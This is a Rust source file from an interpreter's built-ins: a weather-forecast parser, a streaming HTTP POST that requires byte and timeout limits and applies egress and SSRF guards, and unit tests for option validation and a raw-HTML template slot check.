    let sunrise = daily
        .get("sunrise")
        .and_then(|v| v.as_array())
        .cloned()
        .unwrap_or_default();
    let sunset = daily
        .get("sunset")
        .and_then(|v| v.as_array())
        .cloned()
        .unwrap_or_default();
    let uv = daily
        .get("uv_index_max")
        .and_then(|v| v.as_array())
        .cloned()
        .unwrap_or_default();
    let gf = |arr: &[serde_json::Value], i: usize| -> f64 {
        arr.get(i).and_then(|v| v.as_f64()).unwrap_or(0.0)
    };
    let gs = |arr: &[serde_json::Value], i: usize| -> String {
        arr.get(i)
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string()
    };
    let mut result = Vec::new();
    for i in 0..dates.len() {
        let code = gf(&codes, i) as i64;
        let desc = wmo_description(code).to_string();
        let uv_val = gf(&uv, i);
        let uv_str = if uv_val < 0.0 {
            String::new()
        } else {
            format!("{:.1}", uv_val)
        };
        result.push(make_date_struct(
            "DayForecast",
            vec![
                ("date", Value::String(gs(&dates, i))),
                ("temp_max", Value::Float(gf(&tmax, i))),
                ("temp_min", Value::Float(gf(&tmin, i))),
                ("precipitation", Value::Float(gf(&precip, i))),
                ("weather_code", Value::Float(gf(&codes, i))),
                ("description", Value::String(desc)),
                ("wind_speed_max", Value::Float(gf(&wind, i))),
                ("sunrise", Value::String(gs(&sunrise, i))),
                ("sunset", Value::String(gs(&sunset, i))),
                ("uv_index", Value::String(uv_str)),
            ],
        ));
    }
    Ok(Value::List(result))
}

// ── №1040 (ZG-9, issue #2145, ADR-0231): http_post_stream — the pull-based
// streaming POST (the llm_stream_open/next/close protocol shape) ──────────
//
// THE LIMITS ARE THE SIGNATURE: opts {max_bytes, timeout_ms} is MANDATORY —
// the missing field is the loud [HTTP_LIMITS_REQUIRED], never a default.
// The budget is enforced DURING the stream (each next() counts against the
// remaining bytes; the over-cap refuses loudly and drops the connection).
// The egress rides the №874 gate_emit + the SSRF pinning + the redirect-none
// (the http_post posture); the №1032 rows judge the sink (sink_kind
// "network").

use std::io::Read as _;
use std::sync::atomic::{AtomicU64, Ordering};

pub const CODE_HTTP_LIMITS_REQUIRED: &str = "HTTP_LIMITS_REQUIRED";

struct StreamSlot {
    reader: reqwest::blocking::Response,
    remaining: f64,
    total: f64,
    chunks: u64,
}

static HTTP_STREAM_SEQ: AtomicU64 = AtomicU64::new(0);
static HTTP_STREAM_SLOT: std::sync::OnceLock<Mutex<Option<StreamSlot>>> =
    std::sync::OnceLock::new();

fn stream_slot() -> &'static Mutex<Option<StreamSlot>> {
    HTTP_STREAM_SLOT.get_or_init(|| Mutex::new(None))
}

fn stream_limits(opts: &Value) -> Result<(f64, f64), String> {
    match opts {
        Value::Struct { fields, .. } => {
            let (mut max_bytes, mut timeout_ms) = (None, None);
            for (k, v) in fields {
                match (k.as_str(), v) {
                    ("max_bytes", Value::Float(f)) if *f > 0.0 && f.is_finite() => {
                        max_bytes = Some(*f)
                    }
                    ("timeout_ms", Value::Float(f)) if *f > 0.0 && f.is_finite() => {
                        timeout_ms = Some(*f)
                    }
                    ("max_bytes", _) | ("timeout_ms", _) => {
                        return Err(crate::interpreter::values::coded_error(
                            CODE_HTTP_LIMITS_REQUIRED,
                            format!("http_post_stream_open: the limit `{k}` must be a finite positive number"),
                        ))
                    }
                    _ => {
                        return Err(crate::interpreter::values::coded_error(
                            CODE_HTTP_LIMITS_REQUIRED,
                            format!(
                                "http_post_stream_open: unknown opts field `{k}` — the limits vocabulary is closed (max_bytes, timeout_ms)"
                            ),
                        ))
                    }
                }
            }
            match (max_bytes, timeout_ms) {
                (Some(b), Some(t)) => Ok((b, t)),
                (missing, _) => {
                    let name = if missing.is_none() { "max_bytes" } else { "timeout_ms" };
                    Err(crate::interpreter::values::coded_error(
                        CODE_HTTP_LIMITS_REQUIRED,
                        format!(
                            "http_post_stream_open: the `{name}` limit is MISSING — streaming without an explicit byte/timeout budget is refused loudly (№1040, ADR-0231 §2)"
                        ),
                    ))
                }
            }
        }
        _ => Err(crate::interpreter::values::coded_error(
            CODE_HTTP_LIMITS_REQUIRED,
            "http_post_stream_open: the opts argument must be a Struct {max_bytes, timeout_ms} — streaming without explicit limits is refused loudly",
        )),
    }
}

/// `http_post_stream_open(url, body, opts) -> Struct<StreamHandle>` — the
/// mandatory-limits streaming POST open: the connection opens, the request
/// goes out, the response reader parks in the process slot.
pub(crate) fn builtin_http_post_stream_open(args: &[Value]) -> Result<Value, String> {
    if args.len() != 3 {
        return Err(crate::interpreter::values::coded_error(
            CODE_HTTP_LIMITS_REQUIRED,
            format!(
                "http_post_stream_open() error: expects 3 arguments (url, body, opts{{max_bytes, timeout_ms}}), got {} — the limits ARE the signature (№1040)",
                args.len()
            ),
        ));
    }
    let url = match &args[0] {
        Value::String(s) => s.clone(),
        other => {
            return Err(format!(
                "http_post_stream_open() expected String as url, got {}",
                other.type_name()
            ))
        }
    };
    let body = match &args[1] {
        Value::String(s) => s.clone(),
        other => {
            return Err(format!(
                "http_post_stream_open() expected String as body, got {}",
                other.type_name()
            ))
        }
    };
    let (max_bytes, timeout_ms) = stream_limits(&args[2])?;

    // №874: the fail-closed egress gate (the http_post posture).
    crate::provenance::gate_emit("http_post_stream_open", body.as_bytes())?;

    let client = apply_ssrf_resolves(
        reqwest::blocking::Client::builder()
            .timeout(std::time::Duration::from_millis(timeout_ms as u64))
            .redirect(reqwest::redirect::Policy::none()),
        &url,
    )?
    .build()
    .map_err(|e| format!("http_post_stream_open(): failed to create client: {}", e))?;

    let resp = client
        .post(&url)
        .header("Content-Type", "application/octet-stream")
        .body(body)
        .send()
        .map_err(|e| {
            classify_transport_error("http_post_stream_open", &e, (timeout_ms / 1000.0) as u64)
        })?;
    let status = resp.status().as_u16();
    if status >= 400 {
        return Err(crate::interpreter::values::coded_error(
            crate::interpreter::values::CODE_HTTP_STATUS,
            format!("http_post_stream_open: upstream status {}", status),
        ));
    }

    let id = HTTP_STREAM_SEQ.fetch_add(1, Ordering::SeqCst);
    *stream_slot().lock().unwrap_or_else(|e| e.into_inner()) = Some(StreamSlot {
        reader: resp,
        remaining: max_bytes,
        total: max_bytes,
        chunks: 0,
    });
    Ok(Value::Struct {
        type_name: "StreamHandle".to_string(),
        fields: [
            (
                "stream_id".to_string(),
                Value::String(format!("stream-{id}")),
            ),
            ("max_bytes".to_string(), Value::Float(max_bytes)),
            ("timeout_ms".to_string(), Value::Float(timeout_ms)),
        ]
        .into_iter()
        .collect(),
    })
}

/// `http_post_stream_next(handle) -> Struct{chunk, bytes}|Unit` — the next
/// chunk (up to 4KiB) against the remaining budget; the over-cap refuses
/// loudly and drops the connection; the EOF reads Unit.
pub(crate) fn builtin_http_post_stream_next(args: &[Value]) -> Result<Value, String> {
    if args.len() != 1 {
        return Err(format!(
            "http_post_stream_next() error: expects 1 argument, got {}",
            args.len()
        ));
    }
    let mut guard = stream_slot().lock().unwrap_or_else(|e| e.into_inner());
    if guard.is_none() {
        return Err(crate::interpreter::values::coded_error(
            CODE_HTTP_LIMITS_REQUIRED,
            "http_post_stream_next: no live stream — open one first (the process slot holds one stream at a time; the close releases it)",
        ));
    }
    // The read happens in a narrow scope (the slot borrow drops before the
    // slot mutations below — the borrow checker's lane).
    let mut buf = [0u8; 4096];
    let read = {
        let Some(slot) = guard.as_mut() else {
            return Err(crate::interpreter::values::coded_error(
                CODE_HTTP_LIMITS_REQUIRED,
                "http_post_stream_next: no live stream",
            ));
        };
        slot.reader.read(&mut buf)
    };
    let read = match read {
        Ok(n) => n,
        Err(e) => {
            // The mid-stream break: drop the slot, the typed failure.
            *guard = None;
            return Err(crate::interpreter::values::coded_error(
                crate::interpreter::values::CODE_HTTP_CONNECT,
                format!(
                    "http_post_stream_next: connection dropped mid-stream: {}",
                    e
                ),
            ));
        }
    };
    if read == 0 {
        let Some(slot) = guard.take() else {
            return Err(crate::interpreter::values::coded_error(
                CODE_HTTP_LIMITS_REQUIRED,
                "http_post_stream_next: no live stream",
            ));
        };
        return Ok(Value::Struct {
            type_name: "StreamEnd".to_string(),
            fields: [
                ("done".to_string(), Value::Bool(true)),
                ("chunks".to_string(), Value::Float(slot.chunks as f64)),
                (
                    "bytes_total".to_string(),
                    Value::Float(slot.total - slot.remaining),
                ),
            ]
            .into_iter()
            .collect(),
        });
    }
    let (remaining, total) = match guard.as_ref() {
        Some(sl) => (sl.remaining, sl.total),
        None => (0.0, 0.0),
    };
    if (read as f64) > remaining {
        // THE BUDGET: the over-cap refuses loudly and drops the connection —
        // never a silent truncation (№1040: the truncation would LAUNDER the
        // partial response into a fake-complete payload).
        *guard = None;
        return Err(crate::interpreter::values::coded_error(
            CODE_HTTP_LIMITS_REQUIRED,
            format!(
                "http_post_stream_next: the max_bytes budget exhausted ({} of {} read; {} needed) — the stream refused loudly, the connection dropped (no silent truncation)",
                total - remaining,
                total,
                read
            ),
        ));
    }
    let Some(slot) = guard.as_mut() else {
        return Err(crate::interpreter::values::coded_error(
            CODE_HTTP_LIMITS_REQUIRED,
            "http_post_stream_next: no live stream",
        ));
    };
    slot.remaining -= read as f64;
    slot.chunks += 1;
    let text = String::from_utf8_lossy(&buf[..read]).to_string();
    Ok(Value::Struct {
        type_name: "StreamChunk".to_string(),
        fields: [
            ("chunk".to_string(), Value::String(text)),
            ("bytes".to_string(), Value::Float(read as f64)),
        ]
        .into_iter()
        .collect(),
    })
}

/// `http_post_stream_close(handle) -> Struct<StreamSummary>|Unit` — release
/// the slot: the summary when a stream was live (the bytes/chunks read),
/// Unit when nothing was open.
pub(crate) fn builtin_http_post_stream_close(args: &[Value]) -> Result<Value, String> {
    if args.len() != 1 {
        return Err(format!(
            "http_post_stream_close() error: expects 1 argument, got {}",
            args.len()
        ));
    }
    let mut guard = stream_slot().lock().unwrap_or_else(|e| e.into_inner());
    match guard.take() {
        Some(slot) => Ok(Value::Struct {
            type_name: "StreamSummary".to_string(),
            fields: [
                ("chunks".to_string(), Value::Float(slot.chunks as f64)),
                (
                    "bytes_read".to_string(),
                    Value::Float(slot.total - slot.remaining),
                ),
                ("budget".to_string(), Value::Float(slot.total)),
            ]
            .into_iter()
            .collect(),
        }),
        None => Ok(Value::Unit),
    }
}

#[cfg(test)]
mod n1060_opts_tests {
    //! №1060 (ZG-12, issue #2208): the egress opts — the CLOSED dictionary
    //! form on the 4th argument of http_post_multipart. The refusals fire
    //! BEFORE any client build or send (no network in these tests).

    use super::*;

    fn multipart_args(opts: Value) -> Vec<Value> {
        vec![
            Value::String("https://invalid.example/upload".to_string()),
            Value::Struct {
                type_name: "Dict".to_string(),
                fields: std::collections::HashMap::new(),
            },
            Value::Struct {
                type_name: "Dict".to_string(),
                fields: std::collections::HashMap::new(),
            },
            opts,
        ]
    }

    #[test]
    fn unknown_opts_field_refuses_loudly() {
        let mut fields = std::collections::HashMap::new();
        fields.insert("bogus".to_string(), Value::Float(1.0));
        let err = builtin_http_post_multipart(&multipart_args(Value::Struct {
            type_name: "Opts".to_string(),
            fields,
        }))
        .expect_err("the closed dictionary must refuse an unknown field");
        assert!(
            err.contains("MPART_OPTS_UNKNOWN_FIELD"),
            "the stable code must name the refusal: {err}"
        );
    }

    #[test]
    fn bad_opts_value_refuses_loudly() {
        let mut fields = std::collections::HashMap::new();
        fields.insert("max_bytes".to_string(), Value::Float(0.5));
        let err = builtin_http_post_multipart(&multipart_args(Value::Struct {
            type_name: "Opts".to_string(),
            fields,
        }))
        .expect_err("a fractional cap must refuse");
        assert!(
            err.contains("MPART_OPTS_BAD_VALUE"),
            "the stable code must name the refusal: {err}"
        );
    }

    #[test]
    fn non_struct_opts_refuse_loudly() {
        let err = builtin_http_post_multipart(&multipart_args(Value::String("512".to_string())))
            .expect_err("a String opts must refuse");
        assert!(
            err.contains("MPART_OPTS_SHAPE"),
            "the stable code must name the refusal: {err}"
        );
    }

    #[test]
    fn empty_opts_pass_validation() {
        // The empty opts struct is a VALID (no-op) form — the refusal
        // would only come from the network send, which this test never
        // reaches (the URL is invalid-domain and the send is not made:
        // the assertion pins the VALIDATION layer only).
        let result = builtin_http_post_multipart(&multipart_args(Value::Struct {
            type_name: "Opts".to_string(),
            fields: std::collections::HashMap::new(),
        }));
        match result {
            Err(e) => assert!(
                !e.contains("MPART_OPTS"),
                "the empty opts must pass the validation layer: {e}"
            ),
            Ok(_) => panic!("the send must not succeed in a test environment"),
        }
    }
}

#[cfg(test)]
mod n765_tests {
    //! №765 (gh#1418, Wave 59 — the audit S-1b): the RAW-slot runtime
    //! backstop — the ungated dynamics (the .mbc path, the external
    //! callers) never carry a plain String into the `{{{ }}}` surface.
    //! The static implicit-coercion gate closes the checked programs at
    //! the call site; this unit pins the RUNTIME backstop itself (the
    //! pub(crate) boundary is the honest access — the external battery
    //! pins the static layers).

    use super::*;

    #[test]
    fn n765_raw_slot_backstop_refuses_plain_string() {
        crate::builtins::http::register_template(
            "N765Card",
            "  <div>{{{ body }}}</div>\n",
            vec!["body".to_string()],
        )
        .expect("the template registers");
        let err = builtin_render(&[
            Value::String("N765Card".to_string()),
            Value::String("plain text".to_string()),
        ])
        .expect_err("the raw slot must refuse a plain String");
        assert!(
            err.contains("RAW_SLOT_NOT_HTML") && err.contains("raw insert"),
            "the refusal must name the raw slot and the class; got: {err}"
        );
    }

    #[test]
    fn n765_raw_slot_accepts_html_value() {
        crate::builtins::http::register_template(
            "N765Card",
            "  <div>{{{ body }}}</div>\n",
            vec!["body".to_string()],
        )
        .expect("the template registers");
        let out = builtin_render(&[
            Value::String("N765Card".to_string()),
            Value::Html("<b>bold</b>".to_string()),
        ])
        .expect("the Html value runs");
        let out_str = match &out {
            Value::Html(h) => h.clone(),
            other => format!("{}", other),
        };
        assert_eq!(out_str, "<div><b>bold</b></div>");
    }
}
